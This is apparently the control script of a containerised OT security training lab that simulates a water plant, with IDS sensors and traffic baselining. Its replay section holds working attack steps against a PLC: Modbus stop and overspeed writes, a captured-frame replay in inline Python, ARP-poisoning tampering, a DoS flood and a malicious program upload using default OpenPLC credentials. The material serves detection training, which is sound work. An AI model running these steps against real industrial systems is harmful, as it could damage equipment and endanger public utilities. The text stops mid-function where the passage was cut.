#!/usr/bin/env bash
# ============================================================
# Stadtwerke Aquavia OT lab - one command to run the plant.
#   lab start | stop | reset | status | logs [svc]
#   lab scenario <name>        switch the plant into a demo/exercise state
#   lab attack <script> [args] run an attacker script
#   lab alerts [N|-f|json|clear] read the Suricata IDS sensor's alerts
#   lab zeek [log] [N|-f]      read the Zeek sensor's logs (ot7-monitor)
#   lab program export|hash|diff|load|approved   PLC1 program integrity (OT 6)
#   lab replay <attack>        re-run an OT 3/OT 6 attack for detection (OT 7)
#   lab baseline [minutes]     capture normal field traffic and summarise it
#   lab selftest               bring it up, check every scenario, report
# ============================================================
set -euo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
COMPOSE="docker compose -f $HERE/docker-compose.yml"
COMPOSE_ALL="$COMPOSE --profile ids"   # includes the optional IDS sensor
CALLER_PWD="$PWD"                      # for relative paths the user passes
cd "$HERE"

# ---- which images ----------------------------------------
# Default: prebuilt linux/amd64 images from GHCR (public, no login needed),
# pulled on the first ./lab start. `./lab build` builds everything from source
# instead and switches the lab to the local otlab/*:dev images (stored in
# aquavia/.env, which docker compose reads too). `./lab images ghcr` goes back.
GHCR_PREFIX="ghcr.io/cyberstepsde/ot-lab/"; GHCR_TAG="1.0"
LOCAL_PREFIX="otlab/"; LOCAL_TAG="dev"
IMAGES=(plc plc2 devices historian ews firewall hmi attacker suricata)
# zeek (OT 7 sensor) is optional: pulled/started on demand by ot7-monitor, so a
# missing zeek image never blocks ./lab start (see _zeek_on).
_envval(){ [ -f "$HERE/.env" ] && sed -n "s/^$1=//p" "$HERE/.env" | tail -1 || true; }
IMG_PREFIX="${IMAGE_PREFIX:-$(_envval IMAGE_PREFIX)}"; IMG_PREFIX="${IMG_PREFIX:-$GHCR_PREFIX}"
IMG_TAG="${IMAGE_TAG:-$(_envval IMAGE_TAG)}";          IMG_TAG="${IMG_TAG:-$GHCR_TAG}"
_img(){ echo "${IMG_PREFIX}$1:${IMG_TAG}"; }

# field IPs
PLC1=10.10.1.10; PLC2=10.10.1.11; S7=10.10.1.20; METER=10.10.1.21
OPCUA=10.10.1.22; CAM=10.10.1.23; UPS=10.10.1.24; HMI_FIELD=10.10.1.5

c_green(){ printf '\033[32m%s\033[0m\n' "$*"; }
c_red(){   printf '\033[31m%s\033[0m\n' "$*"; }
c_dim(){   printf '\033[2m%s\033[0m\n' "$*"; }

_in_plc(){ docker exec aquavia-plc1 "$@"; }

# run a command with a hard time limit (macOS has no `timeout`). Keeps stdin
# (the heredocs below), and the watchdog does not hold stdout, so $(...) returns
# as soon as the command does. A hung `docker exec` used to stall the whole lab.
_tmo(){ # seconds cmd...
  local t="$1"; shift
  "$@" <&0 &
  local pid=$!
  ( sleep "$t"; kill -9 "$pid" 2>/dev/null ) >/dev/null 2>&1 &
  local dog=$!
  wait "$pid" 2>/dev/null; local rc=$?
  kill "$dog" 2>/dev/null; wait "$dog" 2>/dev/null
  return $rc
}

# read/write PLC1 from inside its own container (localhost:502) - independent
# of the firewall, so interlock tests work even when segmentation blocks the
# attacker. kind: ir/hr ; for write pass a 4th arg (value).
_plc_local(){ # kind addr [value]
  _tmo 10 docker exec -i aquavia-plc1 /workdir/.venv/bin/python3 - "$1" "$2" "${3:-}" <<'PY' 2>/dev/null || echo ERR
import sys
from pymodbus.client.sync import ModbusTcpClient
kind,addr=sys.argv[1],int(sys.argv[2]); val=sys.argv[3] if len(sys.argv)>3 else ""
c=ModbusTcpClient("127.0.0.1",port=502,timeout=2)
if not c.connect(): print("ERR"); sys.exit()
try:
    if val!="":
        c.write_register(addr,int(val),unit=1); print("OK")
    elif kind=="ir": print(c.read_input_registers(addr,count=1,unit=1).registers[0])
    elif kind=="hr": print(c.read_holding_registers(addr,count=1,unit=1).registers[0])
    else: print("ERR")
except Exception: print("ERR")
c.close()
PY
}

# run a modbus read from inside the attacker (has pymodbus3)
_mb_read(){ # ip type addr  -> prints value or ERR (retries, so it is robust
            # through the firewall right after a restart)
  _tmo 15 docker exec -i aquavia-attacker python3 - "$1" "$2" "$3" <<'PY' 2>/dev/null || echo ERR
import sys,time
from pymodbus.client import ModbusTcpClient
ip,kind,addr=sys.argv[1],sys.argv[2],int(sys.argv[3])
def once():
    c=ModbusTcpClient(ip,port=502,timeout=2)
    if not c.connect(): return None
    try:
        if kind=="ir": return c.read_input_registers(addr,count=1,slave=1).registers[0]
        if kind=="hr": return c.read_holding_registers(addr,count=1,slave=1).registers[0]
        if kind=="co": return int(c.read_coils(addr,count=1,slave=1).bits[0])
    except Exception: return None
    finally: c.close()
    return None
for _ in range(4):
    v=once()
    if v is not None: print(v); break
    time.sleep(0.6)
else:
    print("ERR")
PY
}

# run a modbus WRITE from inside the attacker. kind: hr (FC6) / co (FC5)
_mb_write(){ # ip kind addr value -> OK or ERR
  _tmo 15 docker exec -i aquavia-attacker python3 - "$1" "$2" "$3" "$4" <<'PY' 2>/dev/null || echo ERR
import sys
from pymodbus.client import ModbusTcpClient
ip,kind,addr,val=sys.argv[1],sys.argv[2],int(sys.argv[3]),int(sys.argv[4])
c=ModbusTcpClient(ip,port=502,timeout=2)
if not c.connect(): print("ERR"); sys.exit()
try:
    r=c.write_register(addr,val,slave=1) if kind=="hr" else c.write_coil(addr,bool(val),slave=1)
    print("ERR" if r.isError() else "OK")
except Exception: print("ERR")
finally: c.close()
PY
}

# ---- IDS sensor (Suricata) -------------------------------
# Off by default (compose profile "ids"). ot3-hardened and ot7-monitor turn it
# on, default turns it off. It sniffs the field + control bridges from the
# Docker host's network namespace (see images/suricata/entrypoint.sh).
_ids_running(){ docker ps --format '{{.Names}}' 2>/dev/null | grep -qx aquavia-suricata; }
_ids_on(){
  _ids_running && { c_dim "IDS sensor already running"; return 0; }
  $COMPOSE_ALL up -d suricata >/dev/null 2>&1 || { c_red "could not start the IDS sensor (image missing? ./lab update, or ./lab build)"; return 1; }
  for _ in $(seq 1 40); do
    docker logs aquavia-suricata 2>&1 | grep -q "Engine started" && { c_green "IDS sensor (Suricata) watching field + control  -> ./lab alerts"; return 0; }
    sleep 1
  done
  c_red "IDS sensor did not report 'Engine started' (see ./lab logs suricata)"; return 1
}
_ids_off(){ if _ids_running; then $COMPOSE_ALL stop suricata >/dev/null 2>&1 || true; fi; }

cmd_alerts(){
  _ids_running || { c_red "IDS sensor is off. Turn it on: ./lab scenario ot7-monitor  (or ot3-hardened)"; return 1; }
  local log=/var/log/suricata
  case "${1:-20}" in
    -f|follow) docker exec aquavia-suricata tail -n 20 -F $log/fast.log ;;
    json|eve)  docker exec aquavia-suricata sh -c "jq -c 'select(.event_type==\"alert\") | {time:.timestamp, src:.src_ip, dst:.dest_ip, sid:.alert.signature_id, alert:.alert.signature, attck:((.alert.metadata.attack_id // []) | join(\",\"))}' $log/eve.json | tail -n 20" ;;
    clear)     docker exec aquavia-suricata sh -c ": > $log/fast.log; : > $log/eve.json"; c_green "alerts cleared" ;;
    *[!0-9]*)  echo "alerts [N|-f|json|clear]"; return 1 ;;
    *)         docker exec aquavia-suricata tail -n "${1:-20}" $log/fast.log ;;
  esac
}

# ---- Zeek sensor (OT 7) ----------------------------------
# Off by default (compose profile "zeek"); ot7-monitor turns it on next to
# Suricata. Sniffs the field bridge from the host netns, like Suricata.
COMPOSE_ZEEK="$COMPOSE --profile zeek"
_zeek_running(){ docker ps --format '{{.Names}}' 2>/dev/null | grep -qx aquavia-zeek; }
_zeek_on(){
  _zeek_running && { c_dim "Zeek sensor already running"; return 0; }
  docker image inspect "$(_img zeek)" >/dev/null 2>&1 || {
    if [ "$IMG_PREFIX" = "$LOCAL_PREFIX" ]; then c_red "zeek image missing: ./lab build (or: docker build -t $(_img zeek) aquavia/images/zeek)"; return 1; fi
    c_dim "pulling the Zeek sensor image..."; $COMPOSE_ZEEK pull zeek >/dev/null 2>&1 || { c_red "could not pull $(_img zeek)"; return 1; }; }
  $COMPOSE_ZEEK up -d zeek >/dev/null 2>&1 || { c_red "could not start the Zeek sensor"; return 1; }
  for _ in $(seq 1 40); do
    docker logs aquavia-zeek 2>&1 | grep -q "\[zeek\] started" && { sleep 2; c_green "Zeek sensor watching the field network  -> ./lab zeek"; return 0; }
    sleep 1
  done
  c_red "Zeek sensor did not start (see ./lab logs zeek)"; return 1
}
_zeek_off(){ if _zeek_running; then $COMPOSE_ZEEK stop zeek >/dev/null 2>&1 || true; $COMPOSE_ZEEK rm -f zeek >/dev/null 2>&1 || true; fi; }

# ./lab zeek [log] [N|-f|raw]   logs: aquavia (default) modbus conn http notice
cmd_zeek(){
  _zeek_running || { c_red "Zeek sensor is off. Turn it on: ./lab scenario ot7-monitor"; return 1; }
  local log="${1:-aquavia}" n="${2:-20}" file jqf
  case "$log" in
    aquavia|registers) file=aquavia_modbus.log
       jqf='"\(.ts|floor|todate) \(.src) -> \(.dst) \(.func) addr=\(.address // "-") qty=\(.quantity // "-")\(if .values then " values=\(.values)" else "" end)"';;
    modbus) file=modbus.log
       jqf='"\(.ts|floor|todate) \(.["id.orig_h"]) -> \(.["id.resp_h"]):\(.["id.resp_p"]) unit=\(.unit // "-") \(.func)\(if .exception then " EXCEPTION=\(.exception)" else "" end)"';;
    conn)  file=conn.log
       jqf='"\(.ts|floor|todate) \(.["id.orig_h"]) -> \(.["id.resp_h"]):\(.["id.resp_p"])/\(.proto) \(.service // "-") state=\(.conn_state // "-") dur=\(.duration // 0 | tostring | .[0:5])s bytes=\(.orig_bytes // 0)/\(.resp_bytes // 0)"';;
    http)  file=http.log
       jqf='"\(.ts|floor|todate) \(.["id.orig_h"]) -> \(.["id.resp_h"]):\(.["id.resp_p"]) \(.method) \(.uri) \(.status_code // "-")"';;
    notice) file=notice.log
       jqf='"\(.ts|floor|todate) \(.note): \(.msg)"';;
    *) echo "zeek [aquavia|modbus|conn|http|notice] [N|-f|raw]"; echo "  logs live in the sensor: docker exec aquavia-zeek ls /var/log/zeek"; return 1;;
  esac
  docker exec aquavia-zeek test -f "/var/log/zeek/$file" || { c_dim "no $file yet (no such traffic seen since the sensor started)"; return 0; }
  case "$n" in
    -f|follow) docker exec aquavia-zeek sh -c "tail -n 10 -F /var/log/zeek/$file | jq -r --unbuffered '$jqf'";;
    raw)       docker exec aquavia-zeek tail -n 5 "/var/log/zeek/$file";;
    *[!0-9]*)  echo "zeek [log] [N|-f|raw]"; return 1;;
    *)         docker exec aquavia-zeek sh -c "tail -n $n /var/log/zeek/$file | jq -r '$jqf'";;
  esac
}

# ./lab rules : reload the Suricata sensor so it reads aquavia/student-rules/local.rules
cmd_rules(){
  _ids_running || { c_red "IDS sensor is off. Turn it on: ./lab scenario ot7-monitor"; return 1; }
  c_dim "restarting the IDS sensor to load aquavia/student-rules/local.rules ..."
  docker restart aquavia-suricata >/dev/null
  for _ in $(seq 1 40); do docker logs --since 60s aquavia-suricata 2>&1 | grep -q "Engine started" && break; sleep 1; done
  docker logs --since 60s aquavia-suricata 2>&1 | grep -E "\[ids\] rules:" | tail -1
  local errs; errs=$(docker exec aquavia-suricata grep -iE "error|failed to parse|invalid" /var/log/suricata/suricata.log 2>/dev/null | grep -iE "local.rules|signature|rule" | tail -10 || true)
  if [ -n "$errs" ]; then c_red "rule errors:"; echo "$errs" | cut -c1-240; return 1; fi
  c_green "rules loaded, no errors. Re-run an attack (./lab replay <attack>) and check ./lab alerts"
}

# ---- replayable attacks (OT 7) ---------------------------
# Write from the HMI's own network namespace: the PLC sees 10.10.1.5, exactly
# like an operator command from the control room.
_hmi_write(){ # kind(hr|co) addr value
  docker run --rm --net container:aquavia-hmi "$(_img attacker)" python3 -c "
import sys
from pymodbus.client import ModbusTcpClient
c=ModbusTcpClient('$PLC1',port=502,timeout=3); c.connect()
r=c.write_register($2,$3,slave=1) if '$1'=='hr' else c.write_coil($2,bool($3),slave=1)
print('OK' if not r.isError() else 'ERR')" 2>/dev/null || echo ERR
}
_attacker_to_it(){ # undo ot3-insider: attacker back on the IT network only
  docker compose -f "$HERE/docker-compose.yml" up -d --force-recreate attacker >/dev/null 2>&1 || true
}
cmd_replay(){
  local a="${1:-}"; shift || true
  case "$a" in
    recon)
      c_dim "== recon: 01_recon.py reads the whole plant (FC1-4), then nmap modbus-discover asks PLC1 who it is (FC17/FC43), from IT"
      cmd_attack 01_recon.py
      docker exec aquavia-attacker nmap -n -Pn -p 502 --script modbus-discover "$PLC1" | grep -E "^502|modbus|sid|Slave|Device" ;;
    stop)
      c_dim "== stop: 02_stop_pumps.py --pump 1 (FC5 coil 0 = OFF) from IT, restart after 10 s"
      cmd_attack 02_stop_pumps.py --pump 1; sleep 10
      cmd_attack 02_stop_pumps.py --pump 1 --restore >/dev/null; c_dim "   pump 1 restarted (FC5 coil 0 = ON)" ;;
    overspeed)
      c_dim "== overspeed: 03_overspeed.py --pump 1 --speed 9999 (FC6 HR10) from IT, restore 50 after"
      cmd_attack 03_overspeed.py --pump 1 --speed 9999
      cmd_attack 03_overspeed.py --pump 1 --restore >/dev/null; c_dim "   restored HR10 = 50" ;;
    replay)
      c_dim "== replay: a sniffer on the field net records the operator (HMI 10.10.1.5) setting pump 1 to 70 %."
      c_dim "   The operator sets it back to 50 %. Later the attacker re-sends the recorded frame byte for byte, from IT."
      local rp="replay-recording-$(date +%H%M%S).pcap"
      _field_pcap 8 "$rp" >/dev/null 2>&1 &
      local cp=$!; sleep 3
      echo "   operator: HR10 := 70 -> $(_hmi_write hr 10 70)"
      wait "$cp" 2>/dev/null || true
      echo "   operator: HR10 := 50 -> $(_hmi_write hr 10 50)"
      local frame
      frame=$(docker run --rm -v "$ROOT/captures":/caps "$(_img attacker)" python3 -W ignore -c "
from scapy.all import rdpcap, IP, TCP
for p in rdpcap('/caps/$rp'):
    if IP in p and TCP in p and p[IP].src=='$HMI_FIELD' and p[TCP].dport==502:
        d=bytes(p[TCP].payload)
        if len(d)==12 and d[7]==6 and d[8:10]==bytes([0,10]): print(d.hex()); break
" 2>/dev/null)
      [ -n "$frame" ] || { c_red "   no operator write recorded (captures/$rp)"; return 1; }
      echo "   recorded (captures/$rp): $frame"
      sleep 5
      docker exec -i aquavia-attacker python3 - "$PLC1" "$frame" <<'PY'
import socket, sys, time
frame = bytes.fromhex(sys.argv[2])     # MBAP (tid, proto 0, len 6, unit 1) + FC6 addr 10 value 70
for i in (1, 2):
    s = socket.create_connection((sys.argv[1], 502), timeout=3)
    s.sendall(frame); resp = s.recv(64); s.close()
    print(f"   attacker: replay #{i} {frame.hex(' ')} -> PLC answered {resp.hex(' ')}")
    time.sleep(2)
PY
      echo "   PLC1 HR10 is now $(_plc_local hr 10) (nobody in the control room asked for that)"; sleep 3
      echo "   operator: HR10 := 50 -> $(_hmi_write hr 10 50)" ;;
    mitm)
      local secs="${1:-25}"
      c_dim "== mitm: attacker joins the field net (ot3-insider), ARP-poisons HMI<->PLC1 for ${secs}s in tamper mode."
      c_dim "   Meanwhile the operator sets pump 1 to 60 %; the MITM rewrites it to 9999 on the wire."
      cmd_scenario ot3-insider >/dev/null; sleep 3
      docker exec aquavia-attacker sh -c "timeout -s INT $secs python3 /attacker/scripts/05_mitm.py --mode tamper --speed 9999 > /tmp/mitm.log 2>&1" &
      local mp=$!; sleep 8
      echo "   operator: HR10 := 60 -> $(_hmi_write hr 10 60)"; sleep 3
      echo "   PLC1 HR10 is now $(_plc_local hr 10)  (operator typed 60)"
      wait "$mp" 2>/dev/null || true
      docker exec aquavia-attacker sh -c "grep -E 'tamper|rewrit|TAMPER|->' /tmp/mitm.log | head -5" | sed 's/^/   mitm: /'
      echo "   operator: HR10 := 50 -> $(_hmi_write hr 10 50)"
      _attacker_to_it; c_dim "   attacker back on IT only (ARP restored by the script)" ;;
    upload)
      local f="${1:-$HERE/images/plc/program/aquavia_pump_stuxnet.st}"
      case "$f" in /*) ;; *) f="$CALLER_PWD/$f";; esac
      [ -f "$f" ] || { c_red "no such file: $f"; return 1; }
      c_dim "== upload: from IT, log in to OpenPLC (openplc/openplc) and upload + run $(basename "$f")"
      docker cp "$f" aquavia-attacker:/tmp/upload.st >/dev/null
      docker exec -i aquavia-attacker python3 - --file /tmp/upload.st --name "Pump Station hotfix" < "$HERE/attacker/scripts/09_program_upload.py"
      c_dim "   undo: ./lab scenario default (or ./lab program approved)" ;;
    dos)
      c_dim "== dos: 06_dos.py, 10 s connection flood against PLC1:502 from IT"
      cmd_attack 06_dos.py --threads 20 --duration 10 | tail -6 ;;
    all)
      local x; for x in recon stop overspeed replay upload mitm; do cmd_replay "$x"; echo; sleep 3; done
      c_dim "upload replaced PLC1's program: ./lab scenario default to restore" ;;
    *)
      echo "replay <attack>   re-run an attack so the sensors can see it (lab only):"
      echo "  recon      01_recon.py: read everything + FC43 device id        (from IT)"
      echo "  stop       02_stop_pumps.py: coil 0 OFF, back ON after 10 s      (from IT)"
      echo "  overspeed  03_overspeed.py: HR10 = 9999, then 50                 (from IT)"
      echo "  replay     operator write recorded + re-sent by the attacker     (from IT)"
      echo "  mitm [s]   05_mitm.py tamper on the field net, operator write -> 9999 (insider)"
      echo "  upload [f] 09_program_upload.py via the OpenPLC web IDE           (from IT)"
      echo "  dos        06_dos.py, 10 s connection flood                      (from IT)"
      echo "  all        recon stop overspeed replay upload mitm"
      [ -z "$a" ] || return 1 ;;
  esac
}

# ---- baseline (OT 7) -------------------------------------
# capture the FIELD bridge (sees HMI<->PLC unicast too) for N minutes, then
# summarise: talkers, function codes, registers. --pcap: summarise a file;
# --compare: show only what a capture has that the baseline does not.
_field_pcap(){ # seconds out-name
  mkdir -p "$ROOT/captures"
  docker run --rm --net host --cap-add NET_RAW --cap-add NET_ADMIN -v "$ROOT/captures":/caps "$(_img attacker)" sh -c '
    dev=$(ip -o -4 addr show | awk "\$4 ~ /^10\.10\.1\.1\// {print \$2; exit}")
    [ -n "$dev" ] || { echo "field bridge not found (lab up?)"; exit 1; }
    timeout '"$1"' tcpdump -i "$dev" -nn -U -w /caps/'"$2"' 2>/dev/null; exit 0'
}
_summary(){ # args for baseline_summary.py (paths relative to captures/)
  docker run --rm -v "$ROOT/captures":/caps -v "$HERE/tools":/tools:ro "$(_img attacker)" python3 -I -W ignore /tools/baseline_summary.py "$@"
}
_cap_path(){ case "$1" in /*) echo "$1";; *) [ -f "$CALLER_PWD/$1" ] && echo "$CALLER_PWD/$1" || echo "$ROOT/captures/$1";; esac; }
cmd_baseline(){
  case "${1:-}" in
    --pcap)    [ -n "${2:-}" ] || { echo "baseline --pcap <file.pcap>"; return 1; }
               local p; p=$(_cap_path "$2"); [ -f "$p" ] || { c_red "no such file: $2"; return 1; }
               cp -n "$p" "$ROOT/captures/" 2>/dev/null || true; _summary "/caps/$(basename "$p")"; return;;
    --compare) [ -n "${3:-}" ] || { echo "baseline --compare <new.pcap> <baseline.pcap>"; return 1; }
               local n b; n=$(_cap_path "$2"); b=$(_cap_path "$3")
               [ -f "$n" ] && [ -f "$b" ] || { c_red "file not found"; return 1; }
               cp -n "$n" "$b" "$ROOT/captures/" 2>/dev/null || true
               _summary "/caps/$(basename "$n")" --compare "/caps/$(basename "$b")"; return;;
  esac
  local mins="${1:-2}" out
  case "$mins" in ''|*[!0-9]*) echo "baseline [minutes] | --pcap <file> | --compare <new.pcap> <baseline.pcap>"; return 1;; esac
  out="baseline-$(date +%Y%m%d-%H%M%S).pcap"
  c_dim "capturing ${mins} min of normal traffic on the field network -> captures/$out (do not attack meanwhile)"
  _field_pcap $((mins * 60)) "$out" || return 1
  _summary "/caps/$out"
  c_green "saved captures/$out  (Wireshark: modbus || tcp.port==8080). Compare an attack later:"
  c_dim "  ./lab capture-field 60 attack.pcap  (run the attack meanwhile)  ->  ./lab baseline --compare attack.pcap $out"
}
cmd_capture_field(){ # seconds [name]
  local secs="${1:-60}" out="${2:-field-$(date +%Y%m%d-%H%M%S).pcap}"
  case "$secs" in ''|*[!0-9]*) echo "capture-field [seconds] [name.pcap]"; return 1;; esac
  c_dim "capturing ${secs}s on the field bridge -> captures/$out"
  _field_pcap "$secs" "$out" && c_green "wrote captures/$out"
}

# make sure every image exists locally: pull the prebuilt ones from GHCR, or,
# in local mode, tell the user to build them.
_ensure_images(){
  local missing=() i
  for i in "${IMAGES[@]}"; do docker image inspect "$(_img "$i")" >/dev/null 2>&1 || missing+=("$i"); done
  [ ${#missing[@]} -eq 0 ] && return 0
  if [ "$IMG_PREFIX" = "$LOCAL_PREFIX" ]; then
    c_red "local images missing (${missing[*]}). Build them: ./lab build   (or use the prebuilt ones: ./lab images ghcr)"
    exit 1
  fi
  c_dim "First run: pulling the lab images (${IMG_PREFIX}*:${IMG_TAG}, ~0.8 GB download, a few minutes)..."
  if ! $COMPOSE_ALL pull; then
    c_red "Pulling the images failed (network? Docker running?)."
    c_red "Retry ./lab start, or build everything from source instead: ./lab build   (~20-30 min)"
    exit 1
  fi
}

# build all images from source and switch the lab to them
cmd_build(){
  c_dim "Building all Aquavia images from source (otlab/*:dev). Takes ~20-30 min the first time..."
  "$HERE/build-images.sh"
  _env_set IMAGE_PREFIX "$LOCAL_PREFIX"; _env_set IMAGE_TAG "$LOCAL_TAG"
  c_green "Built. The lab now uses your local images (switch back: ./lab images ghcr). Next: ./lab start"
}

# show or switch the image source
cmd_images(){
  case "${1:-}" in
    ghcr)  _env_del IMAGE_PREFIX; _env_del IMAGE_TAG; c_green "Using prebuilt images: ${GHCR_PREFIX}*:${GHCR_TAG} (pulled on ./lab start)";;
    local) _env_set IMAGE_PREFIX "$LOCAL_PREFIX"; _env_set IMAGE_TAG "$LOCAL_TAG"; c_green "Using local images: ${LOCAL_PREFIX}*:${LOCAL_TAG} (build them: ./lab build)";;
    "")    echo "images: ${IMG_PREFIX}<name>:${IMG_TAG}"; echo "switch: ./lab images ghcr|local";;
    *)     c_red "images ghcr|local"; return 1;;
  esac
  return 0
}

# pull newer prebuilt images and recreate what changed
cmd_update(){
  [ "$IMG_PREFIX" = "$LOCAL_PREFIX" ] && { c_red "Local-image mode: rebuild with ./lab build (or ./lab images ghcr)"; return 1; }
  $COMPOSE_ALL pull && $COMPOSE up -d && c_green "Updated to the latest ${IMG_PREFIX}*:${IMG_TAG} images."
}

cmd_start(){
  _ensure_images
  c_dim "Starting Aquavia (ruleset: ${FW_RULESET:-permissive})..."
  $COMPOSE up -d
  c_green "Up. FUXA http://localhost:1881  |  OpenPLC http://localhost:8080 (openplc/openplc)  |  Historian http://localhost:8086"
  c_dim "Attacker shell: docker exec -it aquavia-attacker bash    (or ./lab attack 01_recon.py)"
}

cmd_stop(){ $COMPOSE_ALL --profile zeek stop; c_green "Stopped (data kept, use 'reset' to wipe)."; }

cmd_reset(){
  _ensure_images
  c_dim "Resetting the plant to a clean default state..."
  FW_RULESET=permissive $COMPOSE_ALL --profile zeek down -v --remove-orphans
  FW_RULESET=permissive $COMPOSE up -d
  c_green "Reset done (default program, permissive firewall)."
}

cmd_logs(){ $COMPOSE_ALL --profile zeek logs -f "${1:-}"; }

cmd_status(){
  echo "Stadtwerke Aquavia - plant status"
  echo "================================="
  local up; up=$($COMPOSE ps --services --filter status=running 2>/dev/null | wc -l | tr -d ' ')
  local all; all=$($COMPOSE ps --services 2>/dev/null | wc -l | tr -d ' ')
  echo "containers running: $up/$all"
  echo
  printf "%-14s %-22s %s\n" SERVICE ENDPOINT STATE
  _chk(){ # name  "host:port or modbus desc"  test
    local name="$1" ep="$2" state="$3"
    if [ "$state" = ok ]; then printf "%-14s %-22s \033[32m%s\033[0m\n" "$name" "$ep" "OK";
    else printf "%-14s %-22s \033[31m%s\033[0m\n" "$name" "$ep" "DOWN"; fi
  }
  # PLC1 runtime: modbus 502 must answer (this is the old "Start PLC" bug check)
  local v; v=$(_mb_read $PLC1 ir 10)
  if [ "$v" != ERR ]; then _chk plc1 "$PLC1:502 (modbus)" ok; else _chk plc1 "$PLC1:502 (modbus)" down; c_red "   ^ PLC1 runtime not answering Modbus - is it in RUN mode?"; fi
  # OpenPLC web
  if curl -fsS -o /dev/null --max-time 4 http://localhost:8080/login 2>/dev/null; then _chk plc1-web "localhost:8080" ok; else _chk plc1-web "localhost:8080" down; fi
  # PLC2
  [ "$(_mb_read $PLC2 ir 0)" != ERR ] && _chk plc2 "$PLC2:502" ok || _chk plc2 "$PLC2:502" down
  # HMI
  if curl -fsS -o /dev/null --max-time 5 http://localhost:1881 2>/dev/null; then _chk hmi "localhost:1881 (FUXA)" ok; else _chk hmi "localhost:1881 (FUXA)" down; fi
  # historian
  if curl -fsS -o /dev/null --max-time 4 http://localhost:8086 2>/dev/null; then _chk historian "localhost:8086" ok; else _chk historian "localhost:8086" down; fi
  # info devices (presence via attacker tcp)
  _tcp(){ docker exec aquavia-attacker bash -c "timeout 2 bash -c '</dev/tcp/$1/$2'" 2>/dev/null && echo ok || echo down; }
  _chk s7       "$S7:102 (S7comm)"   "$(_tcp $S7 102)"
  _chk meter    "$METER:502 (modbus)" "$(_mb_read $METER ir 0 | grep -q ERR && echo down || echo ok)"
  _chk opcua    "$OPCUA:4840 (opcua)" "$(_tcp $OPCUA 4840)"
  _chk camera   "$CAM:80 (http)"     "$(_tcp $CAM 80)"
  _chk ups      "$UPS:80 (http)"     "$(_tcp $UPS 80)"
  echo
  # live process snapshot
  local sp pr fl lvl cl
  sp=$(_mb_read $PLC1 ir 10); pr=$(_mb_read $PLC1 ir 2); fl=$(_mb_read $PLC1 ir 3)
  lvl=$(_mb_read $PLC2 ir 0); cl=$(_mb_read $PLC2 ir 1)
  echo "process: pump1 speed=${sp}%  discharge=${pr}mbar  flow=${fl}L/s  reservoir=$([ "$lvl" = ERR ] && echo ? || echo $((lvl/10)))%  chlorine=$([ "$cl" = ERR ] && echo ? || echo "0.$cl")mg/L"
  if _zeek_running; then echo "zeek sensor: ON (./lab zeek)"; fi
  if _ids_running; then echo "ids sensor: ON ($(docker exec aquavia-suricata sh -c 'grep -c . /var/log/suricata/fast.log' 2>/dev/null || echo 0) alerts -> ./lab alerts)"; else echo "ids sensor: off (./lab scenario ot7-monitor)"; fi
  echo "firewall ruleset: $(docker exec aquavia-firewall sh -c 'iptables -S FORWARD | head -1' 2>/dev/null || echo '?')"
}

# compile+run a different ST program on PLC1 and restart the runtime in RUN mode
_plc_program(){ # st-filename (already in the image's st_files_default)
  local st="$1"
  c_dim "loading PLC1 program: $st"
  docker exec aquavia-plc1 bash -c "
    cp -n /workdir/webserver/st_files_default/$st /docker_persistent/st_files/ 2>/dev/null || true
    cd /workdir/webserver && ./scripts/compile_program.sh $st >/tmp/compile.log 2>&1 && \
    echo '$st' > /docker_persistent/active_program && \
    sqlite3 /docker_persistent/openplc.db \"UPDATE Settings SET Value='true' WHERE Key='Start_run_mode'\"
  "
  # restart just the PLC so webserver boots the new program in RUN mode
  $COMPOSE restart plc1 >/dev/null
  c_dim "waiting for PLC1 runtime..."
  # wait on the PLC's OWN localhost (firewall-independent, fast)
  for i in $(seq 1 25); do [ "$(_plc_local ir 10)" != ERR ] && { c_green "PLC1 running $st"; return 0; }; sleep 1; done
  c_red "PLC1 did not come back on Modbus"; return 1
}

# ---- firmware analysis (OT 6: analyse an unknown image) ---
# Runs the unpack/compare inside the attacker image (Kali-style tooling:
# binwalk, unsquashfs, strings, file, diff). The lab ships two images in
# aquavia/firmware/images/; students can also point these at any image.
FW_DIR="$HERE/firmware/images"
_fw_run(){ # mount firmware/ + caller dir read-only into the attacker, run a cmd
  docker run --rm -v "$HERE/firmware":/fw:ro -v "$CALLER_PWD":/pwd:ro -w /work \
    "$(_img attacker)" bash -lc "$1"
}
_fw_resolve(){ # map a user arg to a path inside the container (/fw or /pwd)
  case "$1" in
    /*) echo "/pwd$1";;                                   # absolute -> under /pwd won't work; use basename
    */*) echo "/pwd/$1";;                                 # relative path from where the user stands
    *.squashfs|*.bin|*.img) [ -f "$FW_DIR/$1" ] && echo "/fw/images/$1" || echo "/pwd/$1";;
    clean|1|v1) echo "/fw/images/aq-fd200-2.4.1.squashfs";;
    update|mod|2|v2) echo "/fw/images/aq-fd200-2.4.2-update.squashfs";;
    *) echo "/fw/images/$1";;
  esac
}
cmd_firmware(){
  local sub="${1:-}"; shift || true
  case "$sub" in
    list)
      echo "lab firmware images (aquavia/firmware/images/):"
      ls -1 "$FW_DIR" 2>/dev/null | sed 's/^/  /'
      echo "aliases: clean = 2.4.1,  update = 2.4.2-update";;
    unpack)
      local img="${1:-clean}" p; p=$(_fw_resolve "$img")
      echo "== firmware: $img =="
      _fw_run "
        f=$p
        echo '--- file type ---'; file \"\$f\"
        echo; echo '--- binwalk (what is inside) ---'; binwalk \"\$f\"
        echo; echo '--- extract + list contents ---'
        mkdir -p /work/x; rm -rf /work/x/*
        if unsquashfs -d /work/x/root \"\$f\" >/dev/null 2>&1; then
          find /work/x/root -type f -o -type l | sed 's#/work/x/root##' | sort | sed 's/^/  /'
          echo; echo '--- interesting strings (versions, telnet, keys, passwords) ---'
          grep -rniE 'telnet|ssh|password|passwd|authorized_keys|version|firmware|0.0.0.0' /work/x/root 2>/dev/null | sed 's#/work/x/root##' | head -30
        else
          echo '  (not squashfs - try: binwalk -e on a real image, or strings)'
          strings \"\$f\" | grep -iE 'telnet|ssh|password|version|firmware' | head -20
        fi" ;;
    compare|diff)
      local a="${1:-clean}" b="${2:-update}" pa pb; pa=$(_fw_resolve "$a"); pb=$(_fw_resolve "$b")
      echo "== firmware compare: $a  ->  $b =="
      _fw_run "
        A=$pa; B=$pb
        echo '--- image sizes / hashes ---'
        for f in \"\$A\" \"\$B\"; do printf '%s  ' \"\$(sha256sum \"\$f\" | cut -c1-16)\"; ls -l \"\$f\" | awk '{print \$5, \$NF}'; done
        rm -rf /work/a /work/b
